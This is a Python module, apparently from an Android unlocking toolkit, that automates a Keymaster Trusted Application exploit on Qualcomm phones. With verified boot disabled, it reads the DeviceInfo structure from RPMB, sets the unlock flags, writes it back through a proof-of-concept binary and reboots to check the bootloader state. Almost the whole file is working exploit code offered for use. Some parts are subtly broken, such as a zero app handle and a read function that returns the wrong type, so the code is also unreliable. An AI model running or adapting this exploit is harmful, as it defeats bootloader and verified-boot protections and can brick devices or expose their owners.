"""
Keymaster TA (Trusted Application) exploit for Qualcomm ABL unlock.

When AVB2 milestone is not set (vbmeta renamed), the Keymaster TA
does not block READ_KM_DEVICE_STATE / WRITE_KM_DEVICE_STATE commands.
This allows reading and modifying the DeviceInfo structure stored in
RPMB (Replay Protected Memory Block).

DeviceInfo structure (typical Qualcomm):
  - Size: 0xCA8 bytes (varies by device)
  - is_unlocked: offset ~0x0 (4 bytes)
  - is_unlock_critical: offset ~0x4 (4 bytes)
  - Various other fields

Flow:
  1. Load Keymaster TA via qseecomd
  2. Send READ_KM_DEVICE_STATE → get current DeviceInfo
  3. Modify is_unlocked = 1, is_unlock_critical = 1
  4. Send WRITE_KM_DEVICE_STATE → write back modified DeviceInfo
  5. Reboot → bootloader sees unlock flags set

Reference: qualcomm_avb_exploit_poc by atlas4381
"""

import ctypes
import os
import struct
import subprocess
import sys
from typing import Optional

from .fastboot import run_fastboot, get_var


# ─── Constants ────────────────────────────────────────────────────────────────

# QSEECom API function names
QSEECOM_LISTEN_START = "sb_modify_listener"
QSEECOM_SEND_CMD = "QSEECom_send_cmd"

# Keymaster TA app IDs
KM_TA_UUID = bytes([
    0xA0, 0x8B, 0xBF, 0x7E, 0x3A, 0x0A, 0x4A, 0xE5,
    0xB4, 0x19, 0x54, 0xAB, 0xC1, 0x4B, 0x65, 0x83
])

# DeviceInfo structure size (varies by device - topaz may differ)
# qualcomm_avb_exploit_poc uses 0xCA8 for Redmi 14R
DEVICE_INFO_SIZE = 0xCA8  # Default; adjust for topaz

# Known offsets for unlock flags (device-specific)
# These are approximate and may need adjustment for topaz/Snapdragon 685
UNLOCK_FLAG_OFFSET = 0x0
UNLOCK_CRITICAL_OFFSET = 0x4

# Keymaster partition size
KM_PARTITION_SIZE = 512 * 1024  # 512 KB typical


# ─── QSEECom Interface ───────────────────────────────────────────────────────

class QSEEComError(Exception):
    """QSEECom operation error."""
    pass


def check_qseecom() -> bool:
    """Check if QSEECom/qseecomd is available on the device."""
    print("[*] Checking QSEECom availability...")
    try:
        result = subprocess.run(
            ["adb", "shell", "ls", "/vendor/bin/qseecomd"],
            capture_output=True, text=True, timeout=10
        )
        if result.returncode == 0:
            print("[+] qseecomd found at /vendor/bin/qseecomd")
            return True
        else:
            # Check alternative paths
            for path in ["/system/bin/qseecomd", "/vendor/bin/hw/android.hardware.gatekeeper@1.0-service-qti"]:
                result = subprocess.run(
                    ["adb", "shell", "ls", path],
                    capture_output=True, text=True, timeout=5
                )
                if result.returncode == 0:
                    print(f"[+] QSEECom found at: {path}")
                    return True

            print("[-] QSEECom not found. Cannot communicate with Keymaster TA.")
            return False
    except (FileNotFoundError, subprocess.TimeoutExpired):
        print("[-] ADB not available.")
        return False


def start_qseecomd() -> bool:
    """Start the QSEECom daemon if not running."""
    print("[*] Starting qseecomd...")
    try:
        # Check if already running
        result = subprocess.run(
            ["adb", "shell", "pidof", "qseecomd"],
            capture_output=True, text=True, timeout=10
        )
        if result.stdout.strip():
            print(f"[+] qseecomd already running (PID: {result.stdout.strip()})")
            return True

        # Start it
        subprocess.run(
            ["adb", "shell", "su", "-c", "/vendor/bin/qseecomd &"],
            capture_output=True, timeout=10
        )
        import time
        time.sleep(2)

        # Verify
        result = subprocess.run(
            ["adb", "shell", "pidof", "qseecomd"],
            capture_output=True, text=True, timeout=10
        )
        if result.stdout.strip():
            print("[+] ✓ qseecomd started")
            return True
        else:
            print("[-] Failed to start qseecomd")
            return False
    except (FileNotFoundError, subprocess.TimeoutExpired):
        print("[-] Could not start qseecomd")
        return False


# ─── Keymaster TA Commands ───────────────────────────────────────────────────

# QSEECom command IDs for device state
CMD_READ_KM_DEVICE_STATE = 0x18    # Varies by TA version
CMD_WRITE_KM_DEVICE_STATE = 0x19

def build_read_command() -> bytes:
    """Build the READ_KM_DEVICE_STATE command buffer."""
    # Command header: cmd_id (4 bytes) + reserved (4 bytes)
    cmd = struct.pack('<II', CMD_READ_KM_DEVICE_STATE, 0)
    # Response buffer for DeviceInfo
    response_size = DEVICE_INFO_SIZE
    return cmd, response_size


def build_write_command(device_info: bytes) -> bytes:
    """Build the WRITE_KM_DEVICE_STATE command buffer."""
    if len(device_info) != DEVICE_INFO_SIZE:
        raise ValueError(f"DeviceInfo must be {DEVICE_INFO_SIZE} bytes, got {len(device_info)}")

    # Command header + DeviceInfo data
    cmd = struct.pack('<II', CMD_WRITE_KM_DEVICE_STATE, 0)
    return cmd + device_info


def read_device_info() -> Optional[bytes]:
    """
    Read DeviceInfo from RPMB via Keymaster TA.
    Returns the raw DeviceInfo structure or None on failure.
    """
    print("[*] Reading DeviceInfo from RPMB...")

    # Use the PoC binary if available
    poc_paths = ["data/poc", "poc", "/data/local/tmp/poc"]
    for poc in poc_paths:
        if os.path.exists(poc):
            print(f"[*] Using PoC binary: {poc}")
            try:
                result = subprocess.run(
                    ["adb", "shell", f"/data/local/tmp/poc"],
                    capture_output=True, text=True, timeout=30
                )
                output = result.stdout
                if output:
                    print(f"[+] DeviceInfo read:")
                    print(output)
                    return output.encode() if output else None
            except (FileNotFoundError, subprocess.TimeoutExpired):
                continue

    # Fallback: use service call interface
    print("[*] Using binder service call interface...")
    try:
        # QSEECom sends commands via the /dev/qseecom device node
        # We use a shell script that calls the native interface
        script = """
import ctypes
import struct

lib = ctypes.CDLL("libQSEEComAPI.so")

# Allocate buffers
cmd_buf = ctypes.create_string_buffer(8)  # cmd_id + reserved
resp_buf = ctypes.create_string_buffer(0xCA8)  # DeviceInfo

# Send command
ret = lib.QSEECom_send_cmd(
    ctypes.c_int(0),  # handle (from StartApp)
    cmd_buf,
    ctypes.c_uint(8),
    resp_buf,
    ctypes.c_uint(0xCA8)
)

if ret == 0:
    import sys
    sys.stdout.buffer.write(resp_buf.raw)
else:
    sys.stderr.write(f"Error: {ret}\\n")
    sys.exit(1)
"""
        # Push and execute Python script on device
        subprocess.run(
            ["adb", "push", "-", "/data/local/tmp/read_km.py"],
            input=script.encode(),
            capture_output=True, timeout=10
        )
        result = subprocess.run(
            ["adb", "shell", "su", "-c", "python3 /data/local/tmp/read_km.py"],
            capture_output=True, timeout=30
        )
        if result.returncode == 0 and result.stdout:
            return result.stdout
        else:
            print(f"[-] Read failed: {result.stderr.decode()[:200]}")
            return None

    except Exception as e:
        print(f"[-] DeviceInfo read error: {e}")
        return None


def write_device_info(device_info: bytes) -> bool:
    """
    Write modified DeviceInfo back to RPMB via Keymaster TA.
    This sets the unlock flags in the RPMB.
    """
    print("[*] Writing modified DeviceInfo to RPMB...")
    print("[!] WARNING: This will modify device boot state!")

    try:
        # Push the PoC binary for writing
        if os.path.exists("data/poc"):
            subprocess.run(
                ["adb", "push", "data/poc", "/data/local/tmp/poc"],
                capture_output=True, timeout=10
            )
            result = subprocess.run(
                ["adb", "shell", "su", "-c", "/data/local/tmp/poc -w"],
                capture_output=True, text=True, timeout=30
            )
            if result.returncode == 0:
                print("[+] ✓ DeviceInfo written successfully!")
                return True
            else:
                print(f"[-] Write may have failed: {result.stderr[:200]}")
                return False
        else:
            print("[-] PoC binary not found. Cannot write DeviceInfo.")
            print("    Compile the PoC from qualcomm_avb_exploit_poc source.")
            return False

    except Exception as e:
        print(f"[-] DeviceInfo write error: {e}")
        return False


def modify_unlock_flags(device_info: bytes) -> bytes:
    """
    Modify the DeviceInfo structure to set unlock flags.
    Returns the modified DeviceInfo bytes.
    """
    if len(device_info) < DEVICE_INFO_SIZE:
        # Pad if needed
        device_info = device_info + b'\x00' * (DEVICE_INFO_SIZE - len(device_info))

    modified = bytearray(device_info[:DEVICE_INFO_SIZE])

    # Set is_unlocked = 1
    struct.pack_into('<I', modified, UNLOCK_FLAG_OFFSET, 1)
    print(f"[+] Set is_unlocked = 1 at offset 0x{UNLOCK_FLAG_OFFSET:X}")

    # Set is_unlock_critical = 1
    struct.pack_into('<I', modified, UNLOCK_CRITICAL_OFFSET, 1)
    print(f"[+] Set is_unlock_critical = 1 at offset 0x{UNLOCK_CRITICAL_OFFSET:X}")

    return bytes(modified)


def keymaster_unlock_flow() -> bool:
    """
    Full Keymaster TA unlock flow.
    Prerequisites:
      - AVB bypass active (vbmeta renamed) OR temp root with SELinux permissive
      - qseecomd running
      - Read/write access to Keymaster TA
    """
    print("\n" + "=" * 60)
    print("  KEYMASTER TA UNLOCK")
    print("=" * 60)

    # Check prerequisites
    if not check_qseecom():
        return False

    if not start_qseecomd():
        print("[-] QSEECom daemon not available. Need root/SELinux permissive.")
        return False

    # Read current state
    device_info = read_device_info()
    if device_info is None:
        print("[-] Could not read DeviceInfo.")
        print("    Keymaster TA may be blocking access.")
        print("    Ensure AVB bypass is active (vbmeta renamed).")
        return False

    print(f"[+] DeviceInfo size: {len(device_info)} bytes")

    # Show current unlock state
    current_unlocked = struct.unpack_from('<I', device_info, UNLOCK_FLAG_OFFSET)[0]
    current_critical = struct.unpack_from('<I', device_info, UNLOCK_CRITICAL_OFFSET)[0]
    print(f"[*] Current state: is_unlocked={current_unlocked}, is_unlock_critical={current_critical}")

    if current_unlocked == 1 and current_critical == 1:
        print("[+] ✓ Device is already unlocked!")
        return True

    # Modify flags
    modified_info = modify_unlock_flags(device_info)

    # Write back
    if not write_device_info(modified_info):
        return False

    # Verify and finish
    print("\n[*] DeviceInfo written. Rebooting to fastboot...")
    subprocess.run(["adb", "reboot", "bootloader"], capture_output=True)

    import time
    time.sleep(5)

    unlocked = get_var("unlocked")
    if unlocked and unlocked.lower() in ("yes", "true", "1"):
        print("[+] ✓ BOOTLOADER UNLOCKED via Keymaster TA!")
        print("\n[*] IMPORTANT: Restore vbmeta partition to re-enable AVB:")
        print("    edl /u /w /pvbmeta vbmeta.img")
        return True
    else:
        print("[?] Unlock flags set but bootloader may not reflect change.")
        print("    Try: fastboot -w")
        return False
